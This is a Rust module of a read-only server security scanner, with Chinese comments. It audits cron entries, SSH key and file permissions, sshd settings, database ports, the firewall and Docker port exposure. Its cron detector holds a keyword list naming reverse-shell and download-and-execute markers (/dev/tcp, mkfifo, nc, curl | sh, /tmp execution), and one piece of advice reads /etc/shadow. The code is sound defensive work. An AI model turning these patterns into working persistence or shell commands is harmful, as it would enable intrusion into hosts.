        // 容器名里不会有 `|`，但端口串里一定有逗号（v4+v6 各一条），
        // 所以只在第一个 `|` 处切开。
        let Some((name, ports)) = line.split_once('|') else {
            continue;
        };
        let name = name.trim();
        let ports = ports.trim();
        if name.is_empty() || ports.is_empty() {
            continue;
        }
        // 只看 `->` 左边的宿主端地址：`0.0.0.0:6379->6379/tcp` 才是发布到所有网卡。
        // `127.0.0.1:6379->6379/tcp` 只绑回环，外面连不上；
        // `6379/tcp`（只有 EXPOSE，没有 -p）根本没有宿主机端口，不算。
        let published_wide = ports.split(',').any(|seg| {
            let seg = seg.trim();
            seg.contains("->") && (seg.starts_with("0.0.0.0:") || seg.starts_with("[::]:"))
        });
        if published_wide {
            out.push((name.to_string(), ports.to_string()));
        }
    }
    out
}

// ---------------------------------------------------------------------------
// 定时任务（cron）持久化
// ---------------------------------------------------------------------------

/// 单个 cron 文件最多读这么多字节。正常配置只有几 KB；设上限是为了防止
/// 某个脚本被误放进 `cron.d` 后把整次扫描拖慢。
const CRON_FILE_LIMIT: u64 = 64 * 1024;

/// 所有文件合计最多解析这么多条。500 条足够覆盖一台正常机器，又给
/// 「被塞满的目录」设了硬边界。
const CRON_ENTRY_LIMIT: usize = 500;

/// evidence 里单行原文最多保留的字符数。超长行不截会把 JSON 撑大，
/// 也会让 `路径:行号` 淹没在正文里。
const CRON_TEXT_LIMIT: usize = 200;

/// evidence 最多给几条。前 10 条足够定位问题。
const CRON_EVIDENCE_LIMIT: usize = 10;

/// 一行 cron 条目的原文与出处。`text` 是 trim 后的完整行，截断只在
/// 生成 evidence 时做——否则第 200 个字符之后的特征会被漏掉。
#[derive(Debug, Clone)]
struct CronEntry {
    /// 实际读取的路径（生产上是 `/etc/crontab` 这种绝对路径）
    file: String,
    /// 行号，从 1 起
    line: usize,
    /// trim 后的原始行
    text: String,
}

/// 注释行、空行、`NAME=value` 环境赋值不需要人工核对。
///
/// 只认「左侧是纯标识符」的赋值：`curl http://x?a=b` 的 `=` 左边带空格和
/// 冒号，不会被当成环境变量而跳过。
fn cron_line_is_noise(line: &str) -> bool {
    if line.starts_with('#') {
        return true;
    }
    match line.split_once('=') {
        Some((name, _)) => {
            let name = name.trim();
            !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        }
        None => false,
    }
}

/// 一行里命中任一特征即算可疑。大小写不敏感；不解析 shell——
/// 这里只负责挑出「值得人看一眼」的行，误报交给人工确认。
///
/// `nc` / `ncat` 例外：它们必须作为独立命令 token 出现，不能按裸子串匹配，
/// 否则 `rsync`、`truncate`、`sync` 这些正常命令都会被当成反弹 shell。
fn cron_line_suspicious(line: &str) -> bool {
    const FEATURES: [&str; 19] = [
        // 下载后执行
        "curl ",
        "wget ",
        "| sh",
        "| bash",
        "sh -c",
        "bash -c",
        // 解码 / 混淆
        "base64",
        "openssl enc",
        "xxd -r",
        "eval ",
        // 反弹 shell / 网络（nc / ncat 由 cron_line_has_netcat 单独判断）
        "/dev/tcp/",
        "mkfifo",
        // 解释器内联
        "python -c",
        "python3 -c",
        "perl -e",
        // 从临时目录执行
        "/tmp/",
        "/dev/shm/",
        "/var/tmp/",
        // 赋权后执行
        "chmod +x",
    ];
    let line = line.to_ascii_lowercase();
    FEATURES.iter().any(|f| line.contains(f)) || cron_line_has_netcat(&line)
}

/// 命令 token 的分隔符。`;`、`|`、`&`、`(` 覆盖 `;nc`、`|nc`、`&& nc`、
/// `$(nc ...` 这些常见写法；`)` 收尾覆盖子 shell 里的 `(nc ...)`。
fn cron_token_boundary(b: u8) -> bool {
    b.is_ascii_whitespace() || matches!(b, b';' | b'|' | b'&' | b'(' | b')')
}

/// `nc` / `ncat` 必须作为**独立命令 token**出现。
///
/// 按空白与控制符切 token 后比较 basename：`/usr/bin/nc` 能命中，
/// `rsync` / `truncate` / `sync` 不会。
fn cron_line_has_netcat(line: &str) -> bool {
    let bytes = line.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        while i < bytes.len() && cron_token_boundary(bytes[i]) {
            i += 1;
        }
        let start = i;
        while i < bytes.len() && !cron_token_boundary(bytes[i]) {
            i += 1;
        }
        if start < i {
            let token = &line[start..i];
            let name = token.rsplit('/').next().unwrap_or(token);
            if name == "nc" || name == "ncat" {
                return true;
            }
        }
    }
    false
}

/// 读所有 cron 持久化位置。`root` 只为测试而存在：生产传 `/`。
///
/// 只读：只 `open` / `read`。文件不存在、权限不足、非 UTF-8 一律跳过；
/// 不执行任何条目，也不分析 shell 语义。
fn read_cron(root: &Path) -> Vec<CronEntry> {
    let etc = root.join("etc");
    let mut files: Vec<PathBuf> = Vec::new();

    files.push(etc.join("crontab"));
    let cron_d = etc.join("cron.d");
    files.extend(probe::list_dir(&cron_d).into_iter().map(|n| cron_d.join(n)));
    files.push(etc.join("anacrontab"));
    for dir in ["cron.hourly", "cron.daily", "cron.weekly", "cron.monthly"] {
        let d = etc.join(dir);
        files.extend(probe::list_dir(&d).into_iter().map(|n| d.join(n)));
    }

    // Debian 把用户 crontab 放在 /var/spool/cron/crontabs，RHEL 直接放
    // /var/spool/cron。只有 Debian 那个目录**不存在**时才回退；
    // 存在但为空是正常的，不能再去读 RHEL 位置。
    let debian_spool = root.join("var/spool/cron/crontabs");
    let spool = if debian_spool.is_dir() {
        debian_spool
    } else {
        root.join("var/spool/cron")
    };
    files.extend(probe::list_dir(&spool).into_iter().map(|n| spool.join(n)));

    let mut entries: Vec<CronEntry> = Vec::new();
    'files: for file in files {
        if !file.is_file() {
            continue;
        }
        let Some(text) = read_cron_file(&file) else {
            continue;
        };
        let name = file.to_string_lossy().to_string();
        for (idx, raw) in text.lines().enumerate() {
            let line = raw.trim();
            if line.is_empty() || cron_line_is_noise(line) {
                continue;
            }
            entries.push(CronEntry {
                file: name.clone(),
                line: idx + 1,
                text: line.to_string(),
            });
            if entries.len() >= CRON_ENTRY_LIMIT {
                break 'files;
            }
        }
    }
    entries
}

/// 读一个文件的前 64 KiB。非 UTF-8 跳过。
fn read_cron_file(path: &Path) -> Option<String> {
    use std::io::Read;

    let mut buf = Vec::new();
    std::fs::File::open(path)
        .ok()?
        .take(CRON_FILE_LIMIT)
        .read_to_end(&mut buf)
        .ok()?;
    match String::from_utf8(buf) {
        Ok(text) => Some(text),
        Err(e) => {
            // 上限正好切在多字节字符中间时，末尾是不完整序列——那是截断
            // 造成的，不是文件编码坏了，取前面合法的部分继续。
            let valid = e.utf8_error().valid_up_to();
            if e.utf8_error().error_len().is_some() {
                return None;
            }
            Some(String::from_utf8_lossy(&e.into_bytes()[..valid]).into_owned())
        }
    }
}

/// 把可疑条目汇成一条 Medium finding。没有命中返回 `None`——
/// 「没扫到」和「扫过、干净」都不该凭空产生一条 finding。
fn cron_finding(entries: &[CronEntry]) -> Option<Finding> {
    let hits: Vec<&CronEntry> = entries
        .iter()
        .filter(|e| cron_line_suspicious(&e.text))
        .collect();
    if hits.is_empty() {
        return None;
    }

    // `{files}` 说「几个文件」，不是「几条命中」：同一文件里的多行只算一个文件。
    let mut files: Vec<&str> = hits.iter().map(|e| e.file.as_str()).collect();
    files.sort_unstable();
    files.dedup();

    Some(Finding {
        id: "cron-suspicious",
        severity: Severity::Medium,
        title: "定时任务里有可疑命令".into(),
        detail: format!(
            "在 {} 个 cron 文件里发现 {} 行包含下载/解码/反弹 shell 等特征。",
            files.len(),
            hits.len()
        ),
        advice: "逐条核对 `crontab -l`、/etc/cron.d、/var/spool/cron/crontabs 与 /tmp 下的脚本；\
                 确认不是自己的任务后，先备份再注释/删除；检查对应脚本内容、网络连接与最近登录；\
                 如确认为入侵，轮换机器上所有凭据。面板不会自动修改 cron。"
            .into(),
        evidence: hits
            .iter()
            .take(CRON_EVIDENCE_LIMIT)
            .map(|e| {
                let text: String = e.text.chars().take(CRON_TEXT_LIMIT).collect();
                format!("{}:{}: {}", e.file, e.line, text)
            })
            .collect(),
    })
}

// ---------------------------------------------------------------------------
// SSH 私钥 / authorized_keys / .ssh 目录的权限与属主
// ---------------------------------------------------------------------------

/// `/home` 下最多看 200 个 home 目录。
#[cfg(unix)]
const MAX_HOMES: usize = 200;

/// 每个 `.ssh` / `/etc/ssh` 目录最多看 200 个条目。
#[cfg(unix)]
const MAX_SSH_ENTRIES: usize = 200;

/// evidence 最多给 10 条；完整数量在 detail 里。
const KEY_EVIDENCE_LIMIT: usize = 10;

/// 一处权限/属主问题。同一个文件上的多个问题合并进 `reasons`，
/// 保证「一个文件一条 evidence」。
#[derive(Debug, Clone)]
struct KeyIssue {
    path: String,
    severity: Severity,
    reasons: Vec<String>,
}

/// 扫描 SSH 密钥与目录权限。只读：只有 `read_dir` 与元数据读取，
/// **不打开私钥文件**。生产传 `/`，测试传临时根。
#[cfg(unix)]
fn scan_ssh_key_files(root: &Path) -> Vec<KeyIssue> {
    use std::fs;

    let homes = read_passwd_homes(root);
    let mut issues = Vec::new();

    // 1. /root/.ssh
    scan_ssh_dir(
        &root.join("root/.ssh"),
        homes.get("/root").copied(),
        &mut issues,
    );

    // 2. /home/*/.ssh —— 只取真实目录：home 本身是软链时不跟过去，
    //    否则扫描范围会跑出 /home。
    if let Ok(rd) = fs::read_dir(root.join("home")) {
        let mut dirs: Vec<PathBuf> = rd
            .filter_map(Result::ok)
            .filter(|e| e.file_type().is_ok_and(|t| t.is_dir()))
            .take(MAX_HOMES)
            .map(|e| e.path())
            .collect();
        dirs.sort();
        for dir in dirs {
            let Some(name) = dir.file_name().and_then(|n| n.to_str()) else {
                continue;
            };
            let logical = format!("/home/{name}");
            scan_ssh_dir(&dir.join(".ssh"), homes.get(&logical).copied(), &mut issues);
        }
    }

    // 3. /etc/ssh/ssh_host_*_key（排除 *.pub）
    scan_host_keys(&root.join("etc/ssh"), &mut issues);

    issues
}

/// 非 unix 没有 mode/uid 可查：返回空结果，而不是造一条假 finding。
#[cfg(not(unix))]
fn scan_ssh_key_files(_root: &Path) -> Vec<KeyIssue> {
    Vec::new()
}

/// 解析 `<root>/etc/passwd` 的 home → uid。坏行（字段不够、uid 非数字、
/// home 不是绝对路径）跳过；读不到返回空表，属主检查随之跳过。
#[cfg(unix)]
fn read_passwd_homes(root: &Path) -> std::collections::BTreeMap<String, u32> {
    let mut homes = std::collections::BTreeMap::new();
    let Some(text) = probe::read_text(root.join("etc/passwd")) else {
        return homes;
    };
    for line in text.lines() {
        let fields: Vec<&str> = line.split(':').collect();
        if fields.len() < 7 {
            continue;
        }
        let Ok(uid) = fields[2].parse::<u32>() else {
            continue;
        };
        let home = fields[5];
        if !home.starts_with('/') {
            continue;
        }
        homes.insert(home.to_string(), uid);
    }
    homes
}

/// 检查一个 `.ssh` 目录：目录本身、authorized_keys 与 `id_*` 私钥。
///
/// 软链一律不跟随——目标可以在任意位置，跟着走等于把扫描范围交给攻击者。
#[cfg(unix)]
fn scan_ssh_dir(dir: &Path, expected_uid: Option<u32>, out: &mut Vec<KeyIssue>) {
    use std::fs;
    use std::os::unix::fs::MetadataExt;

    let Ok(meta) = fs::symlink_metadata(dir) else {
        return;
    };
    let kind = meta.file_type();
    if kind.is_symlink() {
        push_issue(
            out,
            dir,
            Severity::Medium,
            vec!["是软链（不跟随；StrictModes 与面板都会拒绝）".into()],
        );
        return;
    }
    if !kind.is_dir() {
        return;
    }

    // 目录只判组/其他可写：读位是「能列目录」，执行位是「能进入」，
    // 都不是 sshd StrictModes 拒绝的对象。
    let mut reasons = Vec::new();
    if let Some(r) = mode_reason(meta.mode(), 0o022) {
        reasons.push(r);
    }
    if let Some(r) = owner_reason(meta.uid(), expected_uid) {
        reasons.push(r);
    }
    push_issue(out, dir, Severity::Medium, reasons);

    let Ok(rd) = fs::read_dir(dir) else {
        return;
    };
    let mut entries: Vec<PathBuf> = rd
        .filter_map(Result::ok)
        .take(MAX_SSH_ENTRIES)
        .map(|e| e.path())
        .collect();
    entries.sort();

    for path in entries {
        let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
            continue;
        };
        let is_authorized = name == "authorized_keys";
        let is_private = name.starts_with("id_") && !name.ends_with(".pub");
        if !is_authorized && !is_private {
            continue;
        }
        let Ok(meta) = fs::symlink_metadata(&path) else {
            continue;
        };
        if meta.file_type().is_symlink() {
            // authorized_keys 指向别处既可能是配置错误，也可能是绕过手段。
            // 私钥软链不在判据表里（只查普通文件），跳过。
            if is_authorized {
                push_issue(
                    out,
                    &path,
                    Severity::Medium,
                    vec!["authorized_keys 是软链（不跟随）".into()],
                );
            }
            continue;
        }
        if !meta.file_type().is_file() {
            continue;
        }

        let mut reasons = Vec::new();
        let mut high = false;
        // 私钥被组/其他用户读 = 凭据泄露，High；authorized_keys 可写是 Medium。
        let mask = if is_private { 0o077 } else { 0o022 };
        if let Some(r) = mode_reason(meta.mode(), mask) {
            high = is_private;
            reasons.push(r);
        }
        if let Some(r) = owner_reason(meta.uid(), expected_uid) {
            reasons.push(r);
        }
        let severity = if high {
            Severity::High
        } else {
            Severity::Medium
        };
        push_issue(out, &path, severity, reasons);
    }
}

/// `/etc/ssh/ssh_host_*_key`：宿主私钥泄露意味着别人能冒充本机做中间人。
/// 只认以 `_key` 结尾的名字，`.pub` 天然不在范围内。
#[cfg(unix)]
fn scan_host_keys(dir: &Path, out: &mut Vec<KeyIssue>) {
    use std::fs;
    use std::os::unix::fs::MetadataExt;

    let Ok(rd) = fs::read_dir(dir) else {
        return;
    };
    let mut entries: Vec<PathBuf> = rd
        .filter_map(Result::ok)
        .take(MAX_SSH_ENTRIES)
        .map(|e| e.path())
        .collect();
    entries.sort();

    for path in entries {
        let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
            continue;
        };
        if !name.starts_with("ssh_host_") || !name.ends_with("_key") {
            continue;
        }
        let Ok(meta) = fs::symlink_metadata(&path) else {
            continue;
        };
        if !meta.file_type().is_file() {
            continue;
        }
        if let Some(r) = mode_reason(meta.mode(), 0o077) {
            push_issue(out, &path, Severity::High, vec![r]);
        }
    }
}

/// `mode` 里 `mask` 覆盖的组/其他位，生成一句人话；没有命中返回 None。
/// mask 只传判定用的位（私钥 0o077、authorized_keys/目录 0o022），
/// 描述也只提这些位，避免把 0644 说成「可写」。
#[cfg(unix)]
fn mode_reason(mode: u32, mask: u32) -> Option<String> {
    let mut parts = Vec::new();
    if mode & mask & 0o444 != 0 {
        parts.push("可读");
    }
    if mode & mask & 0o222 != 0 {
        parts.push("可写");
    }
    if mode & mask & 0o111 != 0 {
        parts.push("可执行");
    }
    if parts.is_empty() {
        return None;
    }
    Some(format!(
        "权限 {:04o}（组/其他{}）",
        mode & 0o7777,
        parts.join("、")
    ))
}

/// 属主与 home 在 `/etc/passwd` 里的 uid 不一致，且属主不是 root。
/// `expected_uid` 为 None（映射不到）时跳过——猜出来的 uid 不能当证据。
#[cfg(unix)]
fn owner_reason(uid: u32, expected_uid: Option<u32>) -> Option<String> {
    let expected = expected_uid?;
    if uid == 0 || uid == expected {
        return None;
    }
    Some(format!(
        "属主 uid {uid} 与 /etc/passwd 中该 home 的 uid {expected} 不一致（且不是 root）"
    ))
}

#[cfg(unix)]
fn push_issue(out: &mut Vec<KeyIssue>, path: &Path, severity: Severity, reasons: Vec<String>) {
    if reasons.is_empty() {
        return;
    }
    out.push(KeyIssue {
        path: path.to_string_lossy().to_string(),
        severity,
        reasons,
    });
}

/// 把密钥问题汇成一条 finding。没有命中返回 `None`——
/// 「没扫到」和「扫过、干净」都不该凭空产生 finding。
fn key_permissions_finding(issues: &[KeyIssue]) -> Option<Finding> {
    if issues.is_empty() {
        return None;
    }
    let high = issues
        .iter()
        .filter(|i| i.severity == Severity::High)
        .count();
    Some(Finding {
        id: "ssh-key-permissions",
        severity: if high > 0 {
            Severity::High
        } else {
            Severity::Medium
        },
        title: "SSH 私钥或公钥文件权限不安全".into(),
        detail: format!(
            "发现 {} 处权限/属主问题，其中 {} 处高风险。",
            issues.len(),
            high
        ),
        advice: "私钥 0600、.ssh 0700、authorized_keys 0600（或 0644 但不可组/其他可写），\
                 属主改为对应用户；`chmod`/`chown` 后确认 sshd 仍能登录。面板不会自动修改权限。"
            .into(),
        evidence: issues
            .iter()
            .take(KEY_EVIDENCE_LIMIT)
            .map(|i| format!("{}: {}", i.path, i.reasons.join("；")))
            .collect(),
    })
}

// ---------------------------------------------------------------------------
// /etc 与临时目录的权限（只读）
// ---------------------------------------------------------------------------

/// `/etc` 递归扫描最多看 2000 个条目。正常机器的 /etc 只有几百个；
/// 上限是给「被塞满的目录」准备的硬边界，避免扫描被拖慢。
#[cfg(unix)]
const MAX_ETC_ENTRIES: usize = 2000;

/// 临时目录每个目录最多看 200 个条目。
#[cfg(unix)]
const MAX_TMP_ENTRIES: usize = 200;

/// 临时目录向下最多看 2 层：`/tmp/x` 是第 1 层，`/tmp/x/y` 是第 2 层。
#[cfg(unix)]
const MAX_TMP_DEPTH: usize = 2;

/// evidence 最多给几条；完整数量在 detail 里。
const FS_EVIDENCE_LIMIT: usize = 10;

/// 一处权限问题。同一路径的多个原因合并进 `reasons`，
/// 保证「一个路径一条 evidence」。
#[derive(Debug, Clone)]
struct FsIssue {
    path: String,
    severity: Severity,
    reasons: Vec<String>,
}

/// 扫描 `<root>/etc` 与 `/tmp`、`/var/tmp`、`/dev/shm` 的持久化权限问题。
/// 只读：只用 `symlink_metadata` / `read_dir`，不打开文件、不修改权限。
/// 生产传 `/`，测试传临时根。
#[cfg(unix)]
fn scan_fs_permissions(root: &Path) -> Vec<FsIssue> {
    let mut issues = Vec::new();
    scan_etc(&root.join("etc"), &mut issues);
    for dir in ["tmp", "var/tmp", "dev/shm"] {
        scan_tmp_dir(&root.join(dir), &mut issues);
    }
    issues
}

/// 非 unix 没有 mode：返回空结果，而不是造一条假 finding。
#[cfg(not(unix))]
fn scan_fs_permissions(_root: &Path) -> Vec<FsIssue> {
    Vec::new()
}

/// 递归扫描 `<root>/etc`。普通文件判「其他用户可写」与 SUID/SGID，
/// 目录只判「其他用户可写」；软链一律不跟随。
///
/// 用栈而不是递归：/etc 的目录深度由磁盘结构决定，栈式遍历配一个
/// 条目上限就能兜住。预算在**入栈时**扣而不是出栈时——否则一个目录
/// 可以把剩余预算份子项全部压栈，条目上限拦不住内存增长。
#[cfg(unix)]
fn scan_etc(etc: &Path, out: &mut Vec<FsIssue>) {
    use std::fs;
    use std::os::unix::fs::MetadataExt;

    // 根目录 /etc 自身也占一个条目预算
    let mut budget = MAX_ETC_ENTRIES.saturating_sub(1);
    let mut stack = vec![etc.to_path_buf()];

    while let Some(path) = stack.pop() {
        let Ok(meta) = fs::symlink_metadata(&path) else {
            continue;
        };
        let kind = meta.file_type();
        if kind.is_symlink() {
            // 目标可以在任意位置；跟着走等于把扫描范围交给攻击者
            continue;
        }
        if kind.is_dir() {
            if meta.mode() & 0o002 != 0 {
                push_fs_issue(
                    out,
                    &path,
                    Severity::High,
                    vec![format!(
                        "权限 {:04o}（目录对其他用户可写）",
                        meta.mode() & 0o7777
                    )],
                );
            }
            if budget == 0 {
                continue;
            }
            let Ok(rd) = fs::read_dir(&path) else {
                continue;
            };
            let take = budget;
            let mut children: Vec<PathBuf> = rd
                .filter_map(Result::ok)
                .take(take)
                .map(|e| e.path())
                .collect();
            budget -= children.len();
            // 排一次序让 evidence 顺序稳定；倒序压栈，弹出时就是字典序
            children.sort();
            stack.extend(children.into_iter().rev());
        } else if kind.is_file() {
            let mode = meta.mode();
            let mut reasons = Vec::new();
            if mode & 0o002 != 0 {
                reasons.push(format!("权限 {:04o}（其他用户可写）", mode & 0o7777));
            }
            if mode & 0o6000 != 0 {
                reasons.push(special_bits_reason(mode));
            }
            push_fs_issue(out, &path, Severity::High, reasons);
        }
    }
}

/// 检查一个临时目录：根目录缺 sticky → Medium；内层普通文件的
/// SUID/SGID → High。软链不跟、缺失/不可读的目录跳过——
/// 精简镜像里没有 /dev/shm 是正常的，不是错误。
#[cfg(unix)]
fn scan_tmp_dir(dir: &Path, out: &mut Vec<FsIssue>) {
    use std::fs;
    use std::os::unix::fs::MetadataExt;

    let Ok(meta) = fs::symlink_metadata(dir) else {
        return;
    };
    let kind = meta.file_type();
    if kind.is_symlink() || !kind.is_dir() {
        return;
    }
    if meta.mode() & 0o1000 == 0 {
        push_fs_issue(
            out,
            dir,
            Severity::Medium,
            vec![format!(
                "权限 {:04o}（目录缺少 sticky 位）",
                meta.mode() & 0o7777
            )],
        );
    }

    // 栈里放 (目录, 层数)；根目录的直接子项是第 1 层。
    let mut stack = vec![(dir.to_path_buf(), 1usize)];
    while let Some((current, depth)) = stack.pop() {
        if depth > MAX_TMP_DEPTH {
            continue;
        }
        let Ok(rd) = fs::read_dir(&current) else {
            continue;
        };
        let mut entries: Vec<PathBuf> = rd
            .filter_map(Result::ok)
            .take(MAX_TMP_ENTRIES)
            .map(|e| e.path())
            .collect();
        entries.sort();
        for path in entries {
            let Ok(meta) = fs::symlink_metadata(&path) else {
                continue;
            };
            let kind = meta.file_type();
            if kind.is_symlink() {
                continue;
            }
            if kind.is_file() && meta.mode() & 0o6000 != 0 {
                push_fs_issue(
                    out,
                    &path,
                    Severity::High,
                    vec![special_bits_reason(meta.mode())],
                );
            } else if kind.is_dir() && depth < MAX_TMP_DEPTH {
                stack.push((path, depth + 1));
            }
        }
    }
}

/// SUID/SGID 的人话。只报实际置上的位——调用方只在
/// `mode & 0o6000 != 0` 时进来，但描述不替调用方猜。
#[cfg(unix)]
fn special_bits_reason(mode: u32) -> String {
    let mut kinds = Vec::new();
    if mode & 0o4000 != 0 {
        kinds.push("SUID");
    }
    if mode & 0o2000 != 0 {
        kinds.push("SGID");
    }
    format!("权限 {:04o}（{}）", mode & 0o7777, kinds.join("+"))
}

/// 落一条问题。同一路径再次出现时合并原因，严重度取高者——
/// 一个 0666 又带 SUID 的文件只应是一条 evidence。
#[cfg(unix)]
fn push_fs_issue(out: &mut Vec<FsIssue>, path: &Path, severity: Severity, reasons: Vec<String>) {
    if reasons.is_empty() {
        return;
    }
    let path = path.to_string_lossy().to_string();
    if let Some(existing) = out.iter_mut().find(|i| i.path == path) {
        if severity == Severity::High {
            existing.severity = Severity::High;
        }
        existing.reasons.extend(reasons);
        return;
    }
    out.push(FsIssue {
        path,
        severity,
        reasons,
    });
}

/// 把权限问题汇成一条 finding。没有命中返回 `None`——
/// 「没扫到」和「扫过、干净」都不该凭空产生 finding。
fn fs_permissions_finding(issues: &[FsIssue]) -> Option<Finding> {
    if issues.is_empty() {
        return None;
    }
    let high = issues
        .iter()
        .filter(|i| i.severity == Severity::High)
        .count();
    Some(Finding {
        id: "fs-permissions",
        severity: if high > 0 {
            Severity::High
        } else {
            Severity::Medium
        },
        title: "发现危险的权限设置".into(),
        detail: format!("发现 {} 处权限问题，其中 {} 处高风险。", issues.len(), high),
        advice: "`/etc` 不应有世界可写文件；临时目录应 1777（sticky）；临时目录里的 SUID/SGID \
                 文件应删除或确认来源。用 `chmod o-w <路径>` / `chmod +t <目录>` / \
                 `chmod u-s,g-s <文件>` 修正后复核；面板不会自动修改权限。"
            .into(),
        evidence: issues
            .iter()
            .take(FS_EVIDENCE_LIMIT)
            .map(|i| format!("{}: {}", i.path, i.reasons.join("；")))
            .collect(),
    })
}

// ---------------------------------------------------------------------------
// 判据（M9-01 的五条 + M9-02b 的 docker-port-bypass）
// ---------------------------------------------------------------------------

fn build_findings(
    ssh: &SshScan,
    ports: &[PortBinding],
    fw: &FirewallFacts,
    docker_ports: &[(String, String)],
) -> Vec<Finding> {
    let mut out: Vec<Finding> = Vec::new();
    let eff = &ssh.facts.effective;
    let root = ssh.get("permit_root_login");
    let pass = ssh.get("password_auth");
    let empty = ssh.get("permit_empty");

    // **没写不等于没开**：默认值已经在 `SshEffective` 里补好了，这里只比较。
    // `PasswordAuthentication` 的 OpenSSH 默认值是 yes——一台从没改过 sshd 的
    // 机器必须按 yes 判，否则正好漏掉最常见的一种情况。要改默认值，
    // 改 `DEFAULT_*` 常量，不用翻到这里。
    let password_on = eff.password_auth == "yes";
    // PermitRootLogin 的默认值是 prohibit-password（OpenSSH 7.0+）。
    // `forced-commands-only` 只允许带 command 的密钥登录，密码进不来，也算安全。
    let root_password_ok = matches!(
        eff.permit_root_login.as_str(),
        "no" | "prohibit-password" | "without-password" | "forced-commands-only"
    );

    if !root_password_ok && password_on {
        let r = root.expect("生效值不是安全取值时，permit_root_login 必然在配置里有值");
        let mut evidence = vec![r.evidence()];
        if let Some(p) = pass {
            evidence.push(p.evidence());
        }
        out.push(Finding {
            id: "ssh-root-password",
            severity: Severity::High,
            title: "root 可以用密码登录 SSH".into(),
            detail: format!(
                "{}；{}。这两个条件同时成立时，爆破成功一次就拿到最高权限的 shell。",
                value_note(root, "PermitRootLogin", "prohibit-password"),
                value_note(pass, "PasswordAuthentication", "yes")
            ),
            advice: format!(
                "在 {} 里把 PermitRootLogin 改成 prohibit-password。也可以写 Drop-in：\
                 /etc/ssh/sshd_config.d/00-zaobot.conf 里写 PermitRootLogin prohibit-password——\
                 **编号必须排在现有文件前面**（首次出现胜出，写成 99- 反而不生效）。\
                 先确认自己的密钥能登录，再 `sshd -t` 校验、`systemctl reload ssh`\
                 （RHEL 上服务名是 sshd）。顺序反了会把自己锁在机器外面。",
                r.file
            ),
            evidence,
        });
    }

    if eff.permit_empty == "yes" {
        // 默认值是 no，生效值为 yes 时必然来自配置，才有原始行可引
        let e = empty.expect("生效值为 yes 时 permit_empty 必然在配置里有值");
        out.push(Finding {
            id: "ssh-empty-password",
            severity: Severity::High,
            title: "SSH 允许空密码登录".into(),
            detail: format!(
                "PermitEmptyPasswords = yes（来自 {}）。空密码账号可以直接登进来。",
                e.origin()
            ),
            advice: "注释或删除这一行（默认值就是 no），`sshd -t` 后 reload。\
                     同时查一遍有没有空哈希的账号：`awk -F: '($2==\"\"){print $1}' /etc/shadow`，\
                     有就 `passwd -l <用户>` 锁掉。"
                .into(),
            evidence: vec![e.evidence()],
        });
    }

    // 数据库端口：一个 ID 只出一条，把所有暴露的端口列在同一份证据里，
    // 否则「高危 4 项」会把一条问题数成四条。
    let exposed: Vec<&PortBinding> = ports
        .iter()
        .filter(|p| p.exposed && DB_PORTS.contains(&p.port))
        .collect();
    if !exposed.is_empty() {
        let mut seen: Vec<u16> = Vec::new();
        let mut evidence: Vec<String> = Vec::new();
        for p in &exposed {
            // 0.0.0.0 与 [::] 是同一件事的两种地址族，evidence 各留一条，
            // 但建议只按端口给一次
            evidence.push(format!("{}（{}）", binding_line(p), db_name(p.port)));
            if !seen.contains(&p.port) {
                seen.push(p.port);
            }
        }
        out.push(Finding {
            id: "db-port-exposed",
            severity: Severity::High,
            title: "数据库端口对公网开放".into(),
            detail: format!(
                "{}。数据库直连公网是最常见的拖库路径；Redis 未授权更是能直接写 crontab 拿 shell。",
                evidence.join("；")
            ),
            advice: db_advice(&seen),
            evidence,
        });
    }

    // 与 ssh-root-password 互斥：root 已经能密码登录时，这条只会把
    // 「高危 1 项」变成「高危 1 项 + 中危 1 项」，稀释真正的信号。
    if password_on && root_password_ok {
        let file = pass.map_or_else(|| MAIN_CONFIG.to_string(), |p| p.file.clone());
        out.push(Finding {
            id: "ssh-password-auth",
            severity: Severity::Medium,
            title: "SSH 开启了密码认证".into(),
            detail: format!(
                "{}；{}。root 不能用密码登录，但任何普通账号都能被爆破，\
                 一个弱口令用户同样是入口——密码可以被猜，密钥不能。",
                value_note(pass, "PasswordAuthentication", "yes"),
                value_note(root, "PermitRootLogin", "prohibit-password")
            ),
            advice: format!(
                "先确认所有需要登录的账号都有 ~/.ssh/authorized_keys，然后在 {} 里把 \
                 PasswordAuthentication 改成 no（要覆盖上面那个值，得让这行先出现），\
                 `sshd -t` 校验后 reload。改完**不要关掉当前会话**，\
                 另开一个窗口验证密钥能进，再退出。",
                file
            ),
            evidence: match pass {
                Some(p) => vec![p.evidence()],
                // 没有可引用的原始行时，把「按默认值判定」这个依据写清楚
                None => vec![format!(
                    "{file}: （整个文件没有 PasswordAuthentication 指令，OpenSSH 默认 yes）"
                )],
            },
        });
    }

    if !fw.enabled {
        let ev: Vec<String> = fw
            .detail
            .lines()
            .filter(|l| !l.trim().is_empty())
            .take(6)
            .map(str::to_string)
            .collect();
        out.push(Finding {
            id: "no-firewall",
            severity: Severity::Medium,
            title: "没有启用的主机防火墙".into(),
            detail: format!(
                "{}。没有第二道闸，任何一个误开在 0.0.0.0 上的端口都是永久暴露；\
                 云厂商的安全组是另一层，不能替代它（内网横向移动它管不了）。",
                fw.summary
            ),
            advice: "Debian/Ubuntu：`apt install ufw` → `ufw default deny incoming` → \
                     `ufw allow <你的 SSH 端口>/tcp` → `ufw enable`。\
                     先放行 SSH 端口再 enable，顺序反了会断连。\
                     RHEL 系用 firewalld：`systemctl enable --now firewalld`。\
                     注意：Docker 发布的端口走自己的 DNAT 链，不经过 ufw 的 INPUT 规则——\
                     开了 ufw 也要在 DOCKER-USER 链里限制来源。"
                .into(),
            evidence: if ev.is_empty() {
                vec![format!("防火墙探测结论：{}（{}）", fw.summary, fw.kind)]
            } else {
                ev
            },
        });
    }

    // **只在防火墙已启用时报**。没有防火墙时 `no-firewall` 已经把同一个风险
    // 讲清楚了，再报一条是重复计数——用户会被要求处理两个其实是同一个的问题。
    // 这条针对的是相反的错觉：「ufw 开了 = 入站管住了」，而容器端口根本不走 INPUT。
    if fw.enabled && !docker_ports.is_empty() {
        let n = docker_ports.len();
        let names: Vec<&str> = docker_ports.iter().map(|(name, _)| name.as_str()).collect();
        out.push(Finding {
            id: "docker-port-bypass",
            severity: Severity::Medium,
            title: "Docker 发布的端口绕过了防火墙".into(),
            detail: format!(
                "{n} 个容器把端口发布到所有网卡：{}。Docker 在 nat 表里做 DNAT \
